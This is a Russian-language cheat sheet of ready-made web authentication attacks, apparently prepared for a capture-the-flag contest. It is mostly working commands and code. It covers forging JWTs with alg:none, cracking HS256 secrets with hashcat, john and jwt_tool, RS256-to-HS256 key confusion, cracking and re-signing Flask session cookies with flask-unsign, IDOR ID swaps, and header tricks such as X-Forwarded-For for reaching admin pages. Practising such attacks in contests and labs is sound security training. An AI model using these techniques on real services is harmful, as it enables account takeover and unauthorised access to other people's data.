# JWT / авторизация / cookie — готовые приёмы

## JWT распознать
Строка из 3 частей через точку, начинается с `eyJ`:
`eyJhbGciOi...­.eyJ1c2Vy...­.подпись`

## Прочитать (без ключа)
```bash
python3 -c "import jwt,sys;print(jwt.decode(sys.argv[1],options={'verify_signature':False}))" ТОКЕН
# или на jwt.io вставь токен
echo 'ЧАСТЬ2' | base64 -d        # payload вручную (добавь = при ошибке)
```

## Атака 1 — alg: none (подпись не проверяется)
Меняем заголовок на `{"alg":"none"}`, payload на нужный (`"admin":true`/`"role":"admin"`), подпись пустая:
```python
import jwt
print(jwt.encode({"user":"admin","role":"admin"}, key="", algorithm="none"))
# вручную: base64url({"alg":"none","typ":"JWT"}) + "." + base64url(payload) + "."
```

## Атака 2 — слабый секрет (HS256) — подбор
```bash
# hashcat
hashcat -m 16500 token.txt ~/ico2027/wordlists/rockyou.txt
# john
john token.txt --wordlist=~/ico2027/wordlists/rockyou.txt --format=HMAC-SHA256
# инструмент jwt_tool (если установлен): перебор + авто-атаки
python3 jwt_tool.py ТОКЕН -C -d ~/ico2027/wordlists/rockyou.txt
```
Узнал секрет — пересобери токен с нужными правами:
```python
import jwt
print(jwt.encode({"user":"admin","role":"admin"}, "НАЙДЕННЫЙ_СЕКРЕТ", algorithm="HS256"))
```
Частые секреты: `secret`, `password`, `key`, `jwt`, `changeme`, `123456`, имя сайта.

## Атака 3 — RS256 → HS256 confusion
Если сервер проверяет RS256, но есть публичный ключ — подпиши HS256, используя публичный ключ как секрет. Делает `jwt_tool ТОКЕН -X k -pk public.pem`.

## Что менять в payload
```json
{"role":"admin"}  {"isAdmin":true}  {"user":"admin"}  {"sub":"1"→"0"}
{"exp": БОЛЬШОЕ_ЧИСЛО}   (продлить)
```

## Cookie / сессия (не JWT)
```bash
echo 'ЗНАЧЕНИЕ_COOKIE' | base64 -d          # часто просто base64 JSON
# Flask session (eyJ... но с точкой и подписью) — flask-unsign:
flask-unsign --decode --cookie 'eyJ...'
flask-unsign --unsign --cookie 'eyJ...' --wordlist ~/ico2027/wordlists/rockyou.txt
flask-unsign --sign --cookie "{'admin': True}" --secret 'НАЙДЕННЫЙ'
```
Приёмы: подделать `role`/`admin`, поменять `user_id` на 1 (IDOR), выставить `is_authenticated`.

## IDOR / Broken Access Control
Меняй число в URL/параметре на чужое:
```
/user/1000  →  /user/1
/api/orders/55  →  /api/orders/1
/download?id=42  →  id=1
?file=myfile.pdf  →  ?file=flag.pdf
```
Пробуй сам `/admin`, `/api/admin`, HTTP-методы (GET→POST/PUT/DELETE), заголовки `X-Forwarded-For: 127.0.0.1`, `X-Original-URL: /admin`.
